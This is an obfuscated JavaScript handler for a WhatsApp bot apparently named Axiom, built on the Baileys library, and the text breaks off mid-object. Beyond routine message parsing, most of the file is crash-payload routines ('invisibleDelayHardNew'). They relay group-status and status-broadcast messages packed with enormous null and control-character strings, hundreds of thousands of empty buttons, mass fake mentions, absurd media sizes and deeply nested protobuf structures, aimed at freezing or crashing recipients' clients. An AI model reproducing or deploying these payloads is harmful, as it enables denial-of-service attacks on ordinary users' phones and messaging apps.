require("./config");
const {
  pawConnect,
  downloadContentFromMessage,
  emitGroupParticipantsUpdate,
  emitGroupUpdate,
  generateWAMessageContent,
  generateWAMessage,
  makeInMemoryStore,
  prepareWAMessageMedia,
  generateWAMessageFromContent,
  MediaType,
  areJidsSameUser,
  WAMessageStatus,
  downloadAndSaveMediaMessage,
  AuthenticationState,
  GroupMetadata,
  initInMemoryKeyStore,
  getContentType,
  MiscMessageGenerationOptions,
  useSingleFileAuthState,
  BufferJSON,
  WAMessageProto,
  MessageOptions,
  WAFlag,
  WANode,
  WAMetric,
  ChatModification,
  MessageTypeProto,
  WALocationMessage,
  ReconnectMode,
  WAContextInfo,
  proto,
  WAGroupMetadata,
  ProxyAgent,
  waChatKey,
  MimetypeMap,
  MediaPathMap,
  WAContactMessage,
  WAContactsArrayMessage,
  WAGroupInviteMessage,
  WATextMessage,
  WAMessageContent,
  WAMessage,
  BaileysError,
  WA_MESSAGE_STATUS_TYPE,
  MediaConnInfo,
  URL_REGEX,
  WAUrlInfo,
  WA_DEFAULT_EPHEMERAL,
  WAMediaUpload,
  mentionedJid,
  processTime,
  Browser,
  MessageType,
  Presence,
  WA_MESSAGE_STUB_TYPES,
  Mimetype,
  relayWAMessage,
  Browsers,
  GroupSettingChange,
  DisconnectReason,
  WASocket,
  getStream,
  WAProto,
  isBaileys,
  AnyMessageContent,
  fetchLatestBaileysVersion,
  templateMessage,
  InteractiveMessage,
  Header
} = require("@whiskeysockets/baileys");
const fs = require("fs");
const path = require("path");
const axios = require("axios");
const fetch = require("node-fetch");
const chalk = require("chalk");
const speed = require("performance-now");
const moment = require("moment-timezone");
const os = require("os");
const util = require("util");
const {
  spawn: spawn,
  exec
} = require("child_process");
const botName = global.botName || "Axiom";
const developerName = global.developerName || "Axiom";
const botVersion = "1.0";
// Mode terakhir yang diterapkan dari remote config (lihat remote-config.js).
// Hanya diterapkan saat nilainya BERUBAH, supaya perintah .self/.public di chat tetap berfungsi.
let _axiomModeApplied = null;
const toJid = _0x467603 => {
  return _0x467603.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
};
module.exports = paw = handler = async (_0x444ab6, _0x499933, _0xec1218, _0x59729c) => {
  try {
    const {
      smsg: _0x496f86,
      formatp: _0x444204,
      tanggal: _0x4d85ff,
      formatDate: _0x3e319a,
      getTime: _0x199268,
      isUrl: _0x969537,
      sleep: _0x33a8ff,
      clockString: _0x206b84,
      runtime: _0x44d478,
      fetchJson: _0x2170d8,
      getBuffer: _0x4562dc,
      jsonformat: _0x143427,
      format: _0x4de249,
      parseMention: _0x2e0a2d,
      getRandom: _0x4c133a,
      getGroupAdmins: _0x9ce1c6
    } = require("./library/lib/myfunc.js");
    const {
      toAudio: _0x5bfc4c,
      toPTT: _0x57fe26,
      toVideo: _0x153400,
      ffmpeg: _0x506720,
      addExifAvatar: _0x1f6eab
    } = require("./library/lib/converter");
    const {
      TelegraPh: _0x574eb7,
      UploadFileUgu: _0x12844e,
      webp2mp4File: _0x486ce0,
      floNime: _0x34b84e
    } = require("./library/lib/uploader");
    const _0x4ac440 = JSON.parse(fs.readFileSync("./database/owner.json"));
    const _0x167d51 = JSON.parse(fs.readFileSync("./database/premium.json"));
    const _0x1f2066 = _0x444ab6.user.id.split(":")[0] + "@s.whatsapp.net";
    const _0x5912e8 = _0x499933.pushName || "No Name";
    const _0x4f93ae = _0x499933.sender;
    const _0x4cb8c2 = _0x499933.sender == _0x1f2066;
    const _0x1c6f8f = await _0x444ab6.toPn(_0x499933.sender);
    const _0x5461a5 = [_0x1f2066, ...global.owner, ..._0x4ac440].map(_0x2ddb54 => _0x2ddb54.includes("@s.whatsapp.net") ? _0x2ddb54 : _0x2ddb54.replace(/[^0-9]/g, "") + "@s.whatsapp.net").includes(_0x1c6f8f);
    // Remote config: terapkan mode (public/self) hanya saat nilainya BERUBAH,
    // supaya perintah .self/.public di chat tetap berfungsi.
    if (typeof global.axiomMode === "string" && global.axiomMode !== _axiomModeApplied) {
      _0x444ab6.public = global.axiomMode === "public";
      _axiomModeApplied = global.axiomMode;
    }
    const _0x2d4bf6 = _0x167d51.map(_0x23049a => _0x23049a.includes("@s.whatsapp.net") ? _0x23049a : _0x23049a.replace(/[^0-9]/g, "") + "@s.whatsapp.net").includes(_0x1c6f8f) || _0x5461a5;
    var _0x57b686 = _0x499933.mtype === "conversation" ? _0x499933.message.conversation : _0x499933.mtype === "imageMessage" ? _0x499933.message.imageMessage.caption : _0x499933.mtype === "videoMessage" ? _0x499933.message.videoMessage.caption : _0x499933.mtype === "extendedTextMessage" ? _0x499933.message.extendedTextMessage.text : _0x499933.mtype === "buttonsResponseMessage" ? _0x499933.message.buttonsResponseMessage.selectedButtonId : _0x499933.mtype === "listResponseMessage" ? _0x499933.message.listResponseMessage.singleSelectReply.selectedRowId : _0x499933.mtype === "templateButtonReplyMessage" ? _0x499933.message.templateButtonReplyMessage.selectedId : _0x499933.mtype === "interactiveResponseMessage" ? JSON.parse(_0x499933.message.interactiveResponseMessage.nativeFlowResponseMessage.paramsJson).id : _0x499933.message?.viewOnceMessage?.message?.interactiveResponseMessage ? JSON.parse(_0x499933.message.viewOnceMessage.message.interactiveResponseMessage.nativeFlowResponseMessage.paramsJson).id : _0x499933.message?.viewOnceMessageV2?.message?.interactiveResponseMessage ? JSON.parse(_0x499933.message.viewOnceMessageV2.message.interactiveResponseMessage.nativeFlowResponseMessage.paramsJson).id : _0x499933.mtype === "messageContextInfo" ? _0x499933.message.buttonsResponseMessage?.selectedButtonId || _0x499933.message.listResponseMessage?.singleSelectReply.selectedRowId || _0x499933.message.InteractiveResponseMessage?.NativeFlowResponseMessage || _0x499933.text : "";
    if (_0x57b686 == undefined) {
      _0x57b686 = "";
    }
    ;
    var _0x2bd6fd = typeof _0x499933.text == "string" ? _0x499933.text : "";
    // Remote config: karakter prefix dari global.prefix (default ".!#÷×/").
    // Dibangun per pesan supaya perubahan config langsung berlaku.
    const _axiomPrefixChars = typeof global.prefix === "string" && global.prefix.length > 0 ? global.prefix : ".!#÷×/";
    const _0x7bb31 = new RegExp("[" + _axiomPrefixChars.replace(/[\]\\^\-]/g, "\\$&") + "]");
    const _0x1b560e = _0x7bb31.test(_0x57b686) ? _0x57b686.match(_0x7bb31)[0] : null;
    const _0x5bfd12 = _0x1b560e ? _0x57b686.startsWith(_0x1b560e) : false;
    const _0x242dc7 = _0x5bfd12 ? _0x57b686.slice(_0x1b560e.length).trim().split(" ").shift().toLowerCase() : "";
    const _0x47c700 = _0x2bd6fd.trim().split(/ +/).slice(1);
    const _0x533a9d = text = _0x47c700.join(" ");
    if (!_0x444ab6.public) {
      if (!_0x499933.fromMe && !_0x5461a5) {
        return;
      }
    }
    ;
    const _0x2772af = _0x499933.chat.endsWith("@g.us");
    const _0x19d0b3 = _0x2772af ? await _0x444ab6.groupMetadata(_0x499933.chat).catch(_0x9fad78 => null) : null;
    const _0x16f6ed = _0x19d0b3?.subject || "";
    const _0x3a3296 = _0x19d0b3?.participants || [];
    const _0x1c6736 = _0x3a3296.length ? await _0x9ce1c6(_0x3a3296) : [];
    const _0x3f006d = _0x1c6736.includes(_0x1f2066 + "@s.whatsapp.net");
    const _0x1e601a = _0x1c6736.includes(_0x1f2066);
    const _0x274709 = _0x1c6736.includes(_0x499933.sender);
    const _0xc96c81 = _0x19d0b3?.owner || "";
    const _0x3541d5 = _0xc96c81 ? _0xc96c81 === _0x499933.sender : _0x1c6736.includes(_0x499933.sender);
    const _0x304fbd = _0x499933.type === "imageMessage" || _0x499933.type === "videoMessage";
    const _0x1af7b7 = _0x499933.quoted || _0x499933;
    const _0x3aa3b2 = _0x1af7b7.mtype == "buttonsMessage" ? _0x1af7b7[Object.keys(_0x1af7b7)[1]] : _0x1af7b7.mtype == "templateMessage" ? _0x1af7b7.hydratedTemplate[Object.keys(_0x1af7b7.hydratedTemplate)[1]] : _0x1af7b7.mtype == "product" ? _0x1af7b7[Object.keys(_0x1af7b7)[0]] : _0x499933.quoted ? _0x499933.quoted : _0x499933;
    const _0x451e7b = _0x3aa3b2.msg || _0x3aa3b2;
    const _0x6605d2 = _0x451e7b.mimetype || "";
    const _0x202781 = fs.readFileSync("./library/media/reply.jpeg");
    const _0x434570 = fs.readFileSync("./library/media/foto.jpeg");
    const _0x4d2b2b = moment().tz("Asia/Jakarta").format("HH:mm:ss");
    let _0xa4ba9f;
    if (_0x4d2b2b >= "19:00:00" && _0x4d2b2b < "23:59:00") {
      _0xa4ba9f = "夜 🌌";
    } else if (_0x4d2b2b >= "15:00:00" && _0x4d2b2b < "19:00:00") {
      _0xa4ba9f = "午後 🌇";
    } else if (_0x4d2b2b >= "11:00:00" && _0x4d2b2b < "15:00:00") {
      _0xa4ba9f = "正午 🏞️";
    } else if (_0x4d2b2b >= "06:00:00" && _0x4d2b2b < "11:00:00") {
      _0xa4ba9f = "朝 🌁";
    } else {
      _0xa4ba9f = "夜明け 🌆";
    }
    const _0x3edf69 = moment(Date.now()).tz("Asia/Jakarta").locale("id").format("HH:mm:ss z");
    const _0x572f54 = moment(Date.now()).tz("Asia/Makassar").locale("id").format("HH:mm:ss z");
    const _0x1e6d83 = moment(Date.now()).tz("Asia/Jayapura").locale("id").format("HH:mm:ss z");
    const _0x254923 = moment(Date.now()).tz("Asia/Jakarta").locale("id").format("a");
    let _0x350217 = new Date();
    let _0x18a6af = new Date(0).getTime() - new Date("1 Januari 2024").getTime();
    let _0x23cf3a = ["Pahing", "Pon", "Wage", "Kliwon", "Legi"][Math.floor((_0x350217 * 1 + _0x18a6af) / 84600000) % 5];
    let _0x7f2dff = _0x350217.toLocaleDateString("id", {
      weekday: "long"
    });
    let _0x1c9ee4 = _0x350217.toLocaleDateString("id", {
      day: "numeric",
      month: "long",
      year: "numeric"
    });
    const _0x1a2100 = {
      key: {
        remoteJid: "0@s.whatsapp.net",
        participant: "0@s.whatsapp.net",
        fromMe: false
      },
      message: {
        contactMessage: {
          displayName: _0x5912e8,
          vcard: "BEGIN:VCARD\nVERSION:3.0\nN:XL;" + _0x5912e8 + ",;;;\nFN:" + _0x5912e8 + "\nitem1.TEL;waid=" + _0x499933.sender.split("@")[0] + ":" + _0x499933.sender.split("@")[0] + "\nitem1.X-ABLabel:Ponsel\nEND:VCARD"
        }
      }
    };
    const _0x3aa8fe = {
      key: {
        remoteJid: "status@broadcast",
        participant: "0@s.whatsapp.net",
        fromMe: false
      },
      message: {
        callLogMesssage: {
          isVideo: true,
          callOutcome: "1",
          durationSecs: "0",
          callType: "REGULAR",
          participants: [{
            jid: "0@s.whatsapp.net",
            callOutcome: "1"
          }]
        }
      }
    };
    const _0x4e3b4b = async _0x3b1546 => {
      await _0x33a8ff(500);
      const _0x368342 = {
        showAdAttribution: false,
        renderLargerThumbnail: false,
        title: "Axiom",
        body: "By Axiom 👋",
        previewType: "VIDEO",
        thumbnail: _0x202781,
        sourceUrl: global.url,
        mediaUrl: global.url
      };
      const _0x34e76f = {
        quoted: _0x1a2100
      };
      return _0x444ab6.sendMessage(_0x499933.chat, {
        contextInfo: {
          mentionedJid: [_0x499933.sender],
          externalAdReply: _0x368342
        },
        text: _0x3b1546
      }, _0x34e76f);
    };
    async function _0x36ef50(_0x209e38) {
      const _0x1c53ed = {
        upload: _0x444ab6.waUploadToServer
      };
      return await prepareWAMessageMedia(_0x209e38, _0x1c53ed);
    }
    if (_0x5bfd12) {
      console.log(chalk.black(chalk.bgWhite("[ PESAN ]")), chalk.black(chalk.bgGreen(new Date())), chalk.black(chalk.bgBlue(_0x2bd6fd || _0x499933.mtype)) + "\n" + chalk.magenta("=> Dari"), chalk.green(_0x499933.sender), chalk.yellow(_0x499933.sender) + "\n" + chalk.blueBright("=> Di"), chalk.green(_0x499933.isGroup ? _0x5912e8 : "Private Chat", _0x499933.chat));
    }
    async function _0xa1d691() {
      try {
        const _0x2c8d01 = fs.openSync("restart.log", "a");
        const _0x5a1b2c = spawn(process.argv[0], process.argv.slice(1), {
          detached: true,
          stdio: ["ignore", _0x2c8d01, _0x2c8d01],
          cwd: process.cwd()
        });
        _0x5a1b2c.unref();
        setTimeout(() => process.exit(0), 2000);
        return "Bot berhasil direstart (lokal).";
      } catch (_0x413d52) {
        return "Gagal restart: " + _0x413d52.message;
      }
    }
    async function _0x4ca510(_0xdb5a8d) {
      if (!_0xdb5a8d.endsWith("@g.us")) {
        throw "@g.us server required";
      }
      group = _0xdb5a8d;
      try {
        await _0x444ab6.groupParticipantsUpdate(group, ["971500000000@s.whatsapp.net"], "add");
        await _0x444ab6.sendPresenceUpdate("composing", group);
      } catch (_0x1dbac1) {
        console.error("error:", _0x1dbac1);
        throw _0x1dbac1;
      }
    }
    async function _0x1b6087(_0x39ce1c) {
      const _0x47fa53 = "\0".repeat(10000) + "\r".repeat(99999);
      const _0x3e8ef5 = "¡".repeat(9999) + "²".repeat(9999) + "".repeat(9999) + "Ô".repeat(9999) + "".repeat(9999) + "{}".repeat(9999) + "[]".repeat(9999) + "()".repeat(9999) + "€".repeat(9999);
      const _0x48a9b4 = _0x47fa53 + _0x3e8ef5;
      const _0x54cb03 = () => Array.from({
        length: 1900
      }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net");
      const _0x230a6d = Array.from({
        length: 56789
      }, () => ({}));
      const _0x38c655 = async (_0x3b8bed, _0x30f850) => await _0x444ab6.relayMessage(_0x39ce1c, {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              body: {
                text: _0x3b8bed
              },
              nativeFlowMessage: {
                buttons: _0x30f850
              },
              contextInfo: {
                mentionedJid: _0x54cb03()
              }
            }
          }
        }
      }, {});
      const _0x3ac60a = async _0x3d3896 => await _0x444ab6.relayMessage(_0x39ce1c, {
        groupStatusMessageV2: {
          message: {
            extendedTextMessage: {
              text: _0x3d3896,
              contextInfo: {
                mentionedJid: _0x54cb03()
              }
            }
          }
        }
      }, {});
      const _0x58e91a = async (_0x3d7882, _0x143eaf, _0x1aac72) => await _0x444ab6.relayMessage(_0x39ce1c, {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              body: {
                text: _0x3d7882
              },
              footer: {
                text: _0x143eaf
              },
              nativeFlowMessage: {
                buttons: _0x1aac72
              },
              contextInfo: {
                mentionedJid: _0x54cb03()
              }
            }
          }
        }
      }, {});
      await _0x38c655(_0x47fa53, _0x230a6d);
      await _0x38c655(_0x3e8ef5, _0x230a6d);
      await _0x38c655(_0x48a9b4, _0x230a6d);
      await _0x3ac60a(_0x47fa53);
      await _0x3ac60a(_0x3e8ef5);
      await _0x3ac60a(_0x48a9b4);
      await _0x58e91a(_0x48a9b4, _0x48a9b4, _0x230a6d);
      await _0x58e91a(_0x47fa53, _0x47fa53, _0x230a6d);
      await _0x58e91a(_0x3e8ef5, _0x3e8ef5, _0x230a6d);
      await _0x3ac60a(_0x48a9b4);
      await _0x3ac60a(_0x47fa53);
      await _0x3ac60a(_0x3e8ef5);
      console.log("invisibleDelayHardNew sent");
    }
    async function _0xc52069(_0x1e2f58) {
      const _0x39d230 = "\0".repeat(10000) + "\r".repeat(99999);
      const _0x55d6bd = "¡".repeat(9999) + "²".repeat(9999) + "".repeat(9999) + "Ô".repeat(9999) + "".repeat(9999) + "{}".repeat(9999) + "[]".repeat(9999) + "()".repeat(9999) + "€".repeat(9999);
      const _0x3ab03d = _0x39d230 + _0x55d6bd;
      const _0x5d1780 = () => Array.from({
        length: 1900
      }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net");
      const _0x1cfa49 = Array.from({
        length: 56789
      }, () => ({}));
      const _0xf99b4e = async (_0x916433, _0xb72905) => await _0x444ab6.relayMessage(_0x1e2f58, {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              body: {
                text: _0x916433
              },
              nativeFlowMessage: {
                buttons: _0xb72905
              },
              contextInfo: {
                mentionedJid: _0x5d1780()
              }
            }
          }
        }
      }, {});
      const _0x3c0dff = async _0x2189b4 => await _0x444ab6.relayMessage(_0x1e2f58, {
        groupStatusMessageV2: {
          message: {
            extendedTextMessage: {
              text: _0x2189b4,
              contextInfo: {
                mentionedJid: _0x5d1780()
              }
            }
          }
        }
      }, {});
      const _0x44934a = async (_0x2310b6, _0xf40df7, _0x11b6e9) => await _0x444ab6.relayMessage(_0x1e2f58, {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              body: {
                text: _0x2310b6
              },
              footer: {
                text: _0xf40df7
              },
              nativeFlowMessage: {
                buttons: _0x11b6e9
              },
              contextInfo: {
                mentionedJid: _0x5d1780()
              }
            }
          }
        }
      }, {});
      await _0xf99b4e(_0x39d230, _0x1cfa49);
      await _0xf99b4e(_0x55d6bd, _0x1cfa49);
      await _0xf99b4e(_0x3ab03d, _0x1cfa49);
      await _0x3c0dff(_0x39d230);
      await _0x3c0dff(_0x55d6bd);
      await _0x3c0dff(_0x3ab03d);
      await _0x44934a(_0x3ab03d, _0x3ab03d, _0x1cfa49);
      await _0x44934a(_0x39d230, _0x39d230, _0x1cfa49);
      await _0x44934a(_0x55d6bd, _0x55d6bd, _0x1cfa49);
      await _0x3c0dff(_0x3ab03d);
      await _0x3c0dff(_0x39d230);
      await _0x3c0dff(_0x55d6bd);
      console.log("invisibleDelayHardNew sent");
    }
    async function _0x5afa26(_0x4316ad, _0xb9fc1b) {
      const _0x366943 = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              header: {
                documentMessage: {
                  url: "https://mmg.whatsapp.net/v/t62.7119-24/583550661_2366231810527044_2211533771736792774_n.enc?ccb=11-4&oh=01_Q5Aa4gE54f2r8LoDblReCmtq2DnGP-mSrNd-omujIcrP313Vlg&oe=6A3DBD88&_nc_sid=5e03e0&mms3=true",
                  mimetype: "application/pdf",
                  fileSha256: "7rOXceVPuGvMTfHN7VXURYOQV2ZmzxQ4xZ6cLM2JNPA=",
                  fileLength: 999999999,
                  pageCount: 1000,
                  mediaKey: "oohdpzQ3uCjBvJWx+2VmRj4bWsCiTvrpUftezu27bs4=",
                  fileName: "Billy.pdf",
                  fileEncSha256: "IT6Goux9voqfI50TST8rtFY9iVmxZenRz55JXZpAR2g=",
                  directPath: "/v/t62.7119-24/583550661_2366231810527044_2211533771736792774_n.enc?ccb=11-4&oh=01_Q5Aa4gE54f2r8LoDblReCmtq2DnGP-mSrNd-omujIcrP313Vlg&oe=6A3DBD88&_nc_sid=5e03e0",
                  mediaKeyTimestamp: "1779839963",
                  thumbnailDirectPath: "/v/t62.36145-24/705860036_1320514133375133_5228808273876536402_n.enc?ccb=11-4&oh=01_Q5Aa4gFkVLVWUFlX-Jk7uj1PdsarcznY5lmVp4lWmmQYdHkPsFhTUQ&oe=6A3DAF40&_nc_sid=5e03e0",
                  thumbnailSha256: "xK2z7ScS2wSQDxLVfdZ5e1BpIe+GsTv8KaVGAfufqjY=",
                  thumbnailEncSha256: "2N98oiJb8xii+D/KYAuHRq7Mg/8OIHFXNZQ5py4g9fM=",
                  jpegThumbnail: null,
                  contextInfo: {},
                  thumbnailHeight: 999,
                  thumbnailWidth: 999,
                  scansSidecar: "pDwqT9IYsTrggiHldJAKrJuoOn7Knn7f2LjPxVpwnhWHFTT0b83iwQ==",
                  scanLengths: [10000000000000000000, 10000000000000000000, 10000000000000000000, 10000000000000000000],
                  midQualityFileSha256: "zBHV83UQlILLcv3tAwnwaSk4FqEkZho3YKidG64duT0="
                }
              },
              body: {
                text: "¡!¿?"
              },
              nativeFlowMessage: {
                buttons: Array.from({
                  length: 500000
                }, () => ({}))
              }
            }
          }
        }
      };
      const _0x101182 = {
        url: "https://mmg.whatsapp.net/v/t62.7118-24/613381757_981708741479682_6415817420190586389_n.enc?ccb=11-4&oh=01_Q5Aa4AGbFJc4Yn7y_Y2gO_4l-ZyX1pyKJJpcCA_a-Wra2rY9SA&oe=69E62DD0&_nc_sid=5e03e0&mms3=true",
        mimetype: "image/jpeg",
        caption: "noname",
        fileSha256: "umQsdlmP4w9dL35/1yb2Wy5x6ypLvSXUy3r7veQ/rNU=",
        fileLength: "109951162777600",
        height: -9999,
        width: 9999,
        mediaKey: "pbSAJfuBxe4QBnJO34YFyM1EX4ZABBJsmW6rhvT+5+I=",
        fileEncSha256: "8frUJ7Tt5d1EXOSWiP/9CBdN4fP2gPV6WPE0sN/IaF4=",
        directPath: "/v/t62.7118-24/613381757_981708741479682_6415817420190586389_n.enc?ccb=11-4&oh=01_Q5Aa4AGbFJc4Yn7y_Y2gO_4l-ZyX1pyKJJpcCA_a-Wra2rY9SA&oe=69E62DD0&_nc_sid=5e03e0",
        mediaKeyTimestamp: "1774107894",
        jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHR0Jdi1hZV1hYjX2Xe5t7l33gsJycsOD/2c7Z////////////////CABEIAEgASAMBIgACEQEDEQH/xAAsAAACAwEBAAAAAAAAAAAAAAAABAIDBQEGAQEAAAAAAAAAAAAAAAAAAAAA/9oADAMBAAIQAxAAAADs6unZ2+aFh/SINqdLCYSpYVKXczcHeKUGr56zGNgaDMfrkKJRqNSqkK6GqjWFw2MvVwxefqbzzDetQJykmZZwN7KAS4BCYFYBYAf/xAAmEAACAgICAgICAgMAAAAAAAAAAAABAgADBBESIQUxE0EQIhVRFDJS/9oACAEBAAE/AMZx8C6BOjHNh2FYLMahbcieZzONYpT84PlOKCi0dSyxa9LqIgLgkghjKwyWWUoQBuGtQG5sd77ambataukeumUVbmXrrqZFr22HcowL7hvWhKfFy/xj8eSiVs708XHa9SmsF+J+hL8T43589bjltDl2NzJ+RrErrMxvGog5v2ZUyceh6lj8VY+v6ldqvXLslVyyn0ejHL41kvJrX5LDt/oRG+Zi1nUutejJDfUGUciv46tciJUl+OCbWEttpyGPK4CZF6Y1YFL8pWWtvUnskyvhcnxuNv8AUFjWW7vmPWtzitCSvszyZqNhrXrgJiPwLkWFSB1C92WKyDsp7luG23ts/QQHdJQAe/crc1uCJjX/ACD9Tpx6lVdOhtTzMtv/AMBgoHuZdy3Wl1ErPFgSOopUNyrfUf5LG/d4QtSnrZldDPx69mFUotRFPcw6BShutP7N6nljuxGgx2sr5IjbleFmH1SZX4jKPtZ/DP8Adgn8SmxzumXirTim2pvUx2L5CFjvuZFyktYf9Elu7q3sJ+9zG7xqihUfrNjiQ1qw34y7DXiPm4Ce7Y3lcEelYzL8ul1DVJVMRwl6kiZALoKgd/bS0fHUR/UF1oGg7AQW2f8AZhJJjqi8eLb67/NTcXBn/8QAFBEBAAAAAAAAAAAAAAAAAAAAQP/aAAgBAgEBPwBP/8QAFBEBAAAAAAAAAAAAAAAAAAAAQP/aAAgBAwEBPwBP/9k=",
        viewOnce: true,
        scansSidecar: "pDwqT9IYsTrggiHldJAKrJuoOn7Knn7f2LjPxVpwnhWHFTT0b83iwQ==",
        scanLengths: [10000000000000000000, 10000000000000000000, 10000000000000000000, 10000000000000000000],
        midQualityFileSha256: "zBHV83UQlILLcv3tAwnwaSk4FqEkZho3YKidG64duT0="
      };
      const _0x4838c1 = {
        imageMessage: _0x101182
      };
      const _0x4d3d2c = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              header: _0x4838c1,
              body: {
                text: "the king"
              },
              nativeFlowMessage: {
                buttons: Array.from({
                  length: 500000
                }, () => ({}))
              }
            }
          }
        }
      };
      const _0x4906d2 = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              locationMessage: {
                degreesLatitude: 9999999999,
                degreesLongitude: 9999999999
              },
              body: {
                text: "¡!"
              },
              nativeFlowMessage: {
                buttons: "\0".repeat(500000)
              }
            }
          }
        }
      };
      const _0x3ab4b2 = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              body: {
                text: "[];"
              },
              nativeFlowMessage: {
                buttons: Array.from({
                  length: 500000
                }, () => ({}))
              }
            }
          }
        }
      };
      const _0x473d1e = {
        url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c&mms3=true",
        directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c",
        mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
        fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
        fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
        fileLength: 20010,
        mediaKeyTimestamp: "1785637793",
        mimetype: "image/jpeg",
        height: 1600,
        width: 1200,
        jpegThumbnail: ""
      };
      const _0x365a84 = [[186, 3], [210, 4], [170, 2]];
      const _0x2fb09d = _0xaaa144 => {
        const _0x360f19 = [];
        while (_0xaaa144 >= 128) {
          _0x360f19.push(_0xaaa144 & 127 | 128);
          _0xaaa144 >>>= 7;
        }
        _0x360f19.push(_0xaaa144);
        return Buffer.from(_0x360f19);
      };
      const _0x5ac95b = (_0x46ff7d, _0x9f1e2b) => Buffer.concat([Buffer.from(_0x46ff7d), _0x2fb09d(_0x9f1e2b.length), _0x9f1e2b]);
      const _0x45b384 = {
        imageMessage: _0x473d1e
      };
      const _0x5bcf62 = proto.Message.encode(proto.Message.fromObject(_0x45b384)).finish();
      const _0x2a7293 = (_0x5861e5, _0x4ad6fb) => {
        let _0x387bf0 = _0x5bcf62;
        for (let _0xd66168 = 0; _0xd66168 < _0x4ad6fb; _0xd66168++) {
          _0x387bf0 = _0x5ac95b(_0x5861e5, _0x5ac95b([10], _0x387bf0));
        }
        return _0x387bf0;
      };
      const _0x4152de = _0x5d4b7f => {
        const _0x11d3d4 = String(_0x5d4b7f || "").trim();
        if (_0x11d3d4.includes("@")) {
          return _0x11d3d4;
        }
        return _0x11d3d4.replace(/\D/g, "") + "@s.whatsapp.net";
      };
      const _0x4f6562 = (Array.isArray(_0xb9fc1b) ? _0xb9fc1b : [_0xb9fc1b]).map(_0x4152de).filter(_0xda752 => _0xda752.length > 15);
      const _0x2b1aa2 = 20;
      const _0x5691db = 1;
      const _0x41421f = 1000;
      const _0x3080eb = {
        length: _0x2b1aa2
      };
      await Promise.all(Array.from(_0x3080eb, async (_0x3032ab, _0x387424) => {
        const _0x266126 = generateWAMessageFromContent(_0xb9fc1b, _0x366943, {});
        await _0x4316ad.relayMessage(_0xb9fc1b, _0x266126.message, {
          messageId: _0x266126.key.id
        });
        const _0x23b456 = generateWAMessageFromContent(_0xb9fc1b, _0x4d3d2c, {});
        await _0x4316ad.relayMessage(_0xb9fc1b, _0x23b456.message, {
          messageId: _0x23b456.key.id
        });
        const _0x2df09d = generateWAMessageFromContent(_0xb9fc1b, _0x4906d2, {});
        await _0x4316ad.relayMessage(_0xb9fc1b, _0x2df09d.message, {
          messageId: _0x2df09d.key.id
        });
        const _0x3d89fe = generateWAMessageFromContent(_0xb9fc1b, _0x3ab4b2, {});
        await _0x4316ad.relayMessage(_0xb9fc1b, _0x3d89fe.message, {
          messageId: _0x3d89fe.key.id
        });
        for (let _0x10a3b9 = 0; _0x10a3b9 < _0x4f6562.length; _0x10a3b9 += _0x5691db) {
          const _0x3bb4b9 = _0x4f6562.slice(_0x10a3b9, _0x10a3b9 + _0x5691db);
          const _0x39438a = _0x10a3b9 === 0;
          if (!_0x39438a) {
            await new Promise(_0x1ea9f7 => setTimeout(_0x1ea9f7, _0x41421f));
          }
          const _0x45b26e = Math.floor(_0x10a3b9 / _0x5691db) + 1;
          const _0x1b3866 = _0x45b26e > 1 ? "n" + _0x45b26e : "n";
          const _0x493d7b = "hks" + Date.now().toString(36).toUpperCase() + _0x1b3866;
          for (let _0x5a3d2a = 0; _0x5a3d2a < _0x365a84.length; _0x5a3d2a++) {
            const _0x301f22 = _0x365a84[_0x5a3d2a];
            let _0x5da2f5 = null;
            for (let _0x1724ff = 5000; _0x1724ff >= 2000 && !_0x5da2f5; _0x1724ff -= 400) {
              try {
                const _0x1fba38 = proto.Message.decode(_0x2a7293(_0x301f22, _0x1724ff));
                proto.Message.encode(_0x1fba38).finish();
                _0x5da2f5 = _0x1fba38;
              } catch (_0x38c16a) {}
            }
            if (!_0x5da2f5) {
              continue;
            }
            await _0x4316ad.relayMessage("status@broadcast", _0x5da2f5, {
              messageId: _0x493d7b,
              statusJidList: _0x3bb4b9,
              additionalNodes: [{
                tag: "meta",
                attrs: {},
                content: [{
                  tag: "mentioned_users",
                  attrs: {},
                  content: _0x3bb4b9.map(_0x480903 => ({
                    tag: "to",
                    attrs: {
                      jid: _0x480903
                    },
                    content: []
                  }))
                }]
              }]
            });
          }
        }
      }));
      const _0x4554c6 = "867051314767696@bot";
      const _0x3e5836 = {
        botForwardedMessage: {
          message: {
            richResponseMessage: {
              messageType: 1,
              submessages: [{
                messageType: 2,
                messageText: "@" + _0x4554c6.split("@")[0]
              }, {
                messageType: 5,
                codeMetadata: {
                  codeLanguage: "javascript",
                  codeBlocks: [{
